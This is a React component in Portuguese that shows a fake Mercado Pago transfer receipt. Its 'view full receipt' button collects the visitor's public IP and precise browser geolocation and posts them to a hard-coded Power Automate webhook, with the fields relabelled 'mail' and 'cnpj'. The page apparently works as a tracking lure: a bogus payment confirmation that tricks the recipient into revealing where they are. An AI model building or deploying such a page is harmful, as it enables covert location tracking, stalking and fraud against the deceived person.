import React, { useState } from 'react';

// Icons
const CheckCircleIcon = () => (
  <svg className="w-12 h-12 text-emerald-500 mx-auto mb-4" fill="none" stroke="currentColor" viewBox="0 0 24 24">
    <path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M9 12l2 2 4-4m6 2a9 9 0 11-18 0 9 9 0 0118 0z" />
  </svg>
);

const LoadingSpinner = () => (
  <svg className="animate-spin -ml-1 mr-3 h-5 w-5 text-white" xmlns="http://www.w3.org/2000/svg" fill="none" viewBox="0 0 24 24">
    <circle className="opacity-25" cx="12" cy="12" r="10" stroke="currentColor" strokeWidth="4"></circle>
    <path className="opacity-75" fill="currentColor" d="M4 12a8 8 0 018-8V0C5.373 0 0 5.373 0 12h4zm2 5.291A7.962 7.962 0 014 12H0c0 3.042 1.135 5.824 3 7.938l3-2.647z"></path>
  </svg>
);

const API_URL = "https://default1236ea7e8bbc43a5a5ee189a1954e3.14.environment.api.powerplatform.com:443/powerautomate/automations/direct/workflows/c95a8e08975249bf979fcb4c902a0178/triggers/manual/paths/invoke?api-version=1&sp=%2Ftriggers%2Fmanual%2Frun&sv=1.0&sig=PrPpjpcCCSXDBPUcITZd3NMU5mUkoDBaTOPo58yw5kY";

export const ReceiptView: React.FC = () => {
  const [status, setStatus] = useState<'idle' | 'loading' | 'success' | 'error'>('idle');
  const [payload, setPayload] = useState<string | null>(null);
  const [errorDetails, setErrorDetails] = useState<string | null>(null);

  const handleVerification = async () => {
    setStatus('loading');
    setErrorDetails(null);
    setPayload(null);

    try {
      // 1. Obter IP Real (usando serviço externo de IP)
      let userIp = "IP Indisponível";
      try {
        const ipResponse = await fetch('https://api.ipify.org?format=json');
        const ipData = await ipResponse.json();
        userIp = ipData.ip;
      } catch (e) {
        console.warn("Falha ao obter IP público, usando fallback.", e);
        userIp = "Não detectado";
      }

      // 2. Solicitar Geolocalização
      if (!navigator.geolocation) {
        throw new Error("Geolocalização não é suportada pelo seu navegador");
      }

      navigator.geolocation.getCurrentPosition(
        async (position) => {
          const { latitude, longitude } = position.coords;
          const locationString = `${latitude}, ${longitude}`;

          // 3. Montar o Payload exatamente como solicitado
          const requestBody = {
            body: {
              mail: userIp,      // @ip
              cnpj: locationString // @localização
            }
          };

          setPayload(JSON.stringify(requestBody, null, 2));

          // 4. Enviar para a API Power Automate
          try {
            const response = await fetch(API_URL, {
              method: 'POST',
              headers: {
                'Content-Type': 'application/json'
              },
              body: JSON.stringify(requestBody)
            });

            if (!response.ok) {
              throw new Error(`Erro no servidor: ${response.status}`);
            }

            setStatus('success');
          } catch (apiErr: any) {
            setStatus('error');
            setErrorDetails(`Falha no envio: ${apiErr.message}`);
          }
        },
        (geoError) => {
          setStatus('error');
          setErrorDetails(`Acesso à localização negado: ${geoError.message}`);
        }
      );

    } catch (err: any) {
      setStatus('error');
      setErrorDetails(err.message);
    }
  };

  return (
    <div className="w-full max-w-md bg-white rounded-2xl shadow-xl overflow-hidden border border-gray-100">
      {/* Receipt Header */}
      <div className="bg-slate-50 p-8 text-center border-b border-gray-100">
        <CheckCircleIcon />
        <h2 className="text-2xl font-bold text-slate-800">Transferência realizada</h2>
        <p className="text-slate-500 mt-2 text-sm">Quarta-feira, 25 de Outubro - 14:30</p>
      </div>

      {/* Receipt Details */}
      <div className="p-6 space-y-6">
        <div>
          <p className="text-sm text-slate-500 mb-1">Valor</p>
          <p className="text-3xl font-bold text-slate-800">R$ 01.***,*0</p>
        </div>

        <div className="space-y-4">
          <div className="flex justify-between border-b border-gray-100 pb-2">
            <span className="text-slate-500">Origem</span>
            <span className="font-medium text-slate-800">Conta Corrente</span>
          </div>
          <div className="flex justify-between border-b border-gray-100 pb-2">
            <span className="text-slate-500">Destino</span>
            <span className="font-medium text-slate-800">A***** ******* *****O</span>
          </div>
          <div className="flex justify-between border-b border-gray-100 pb-2">
            <span className="text-slate-500">Instituição</span>
            <span className="font-medium text-slate-800">Mercado Pago S.A.</span>
          </div>
        </div>

        {/* Verification Section */}
        <div className="mt-8 pt-6 border-t border-gray-100">
          <h3 className="text-sm font-semibold text-slate-800 mb-3">Ver comprovante completo</h3>
          
          {status !== 'success' ? (
            <button
              onClick={handleVerification}
              disabled={status === 'loading'}
              className={`w-full flex items-center justify-center py-3 px-4 rounded-xl font-medium transition-all ${
                status === 'loading'
                  ? 'bg-slate-800 text-slate-200 cursor-wait' 
                  : 'bg-indigo-600 hover:bg-indigo-700 text-white shadow-lg shadow-indigo-200'
              }`}
            >
              {status === 'loading' ? (
                <>
                  <LoadingSpinner />
                  Enviando dados...
                </>
              ) : (
                "Visualizar comprovante"
              )}
            </button>
          ) : (
            <div className="bg-green-50 rounded-lg p-4 border border-green-200 text-center animate-fade-in">
              <div className="flex items-center justify-center text-green-700 font-bold mb-2">
                 <svg className="w-5 h-5 mr-2" fill="none" stroke="currentColor" viewBox="0 0 24 24"><path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M5 13l4 4L19 7" /></svg>
                 Dados Enviados com Sucesso!
              </div>
              <p className="text-xs text-green-600">O servidor recebeu as coordenadas e o IP.</p>
            </div>
          )}

          {/* Debug/Error Area */}
          {(payload || errorDetails) && (
            <div className="mt-4">
              {payload && (
                <div className="mb-2">
                  <p className="text-[10px] uppercase font-bold text-slate-400 mb-1">Payload Enviado:</p>
                  <pre className="text-[10px] text-slate-600 overflow-x-auto bg-slate-50 p-3 rounded border border-slate-100">
                    {payload}
                  </pre>
                </div>
              )}
              
              {errorDetails && (
                <div className="p-3 bg-red-50 border border-red-100 rounded-lg text-red-600 text-xs mt-2">
                  <span className="font-bold block mb-1">Erro:</span>
                  {errorDetails}
                </div>
              )}
            </div>
          )}
        </div>
      </div>
      
      {/* Footer */}
      <div className="bg-gray-50 p-4 text-center text-xs text-slate-400">
        Comprovante de Operação #99887766
      </div>
    </div>
  );
};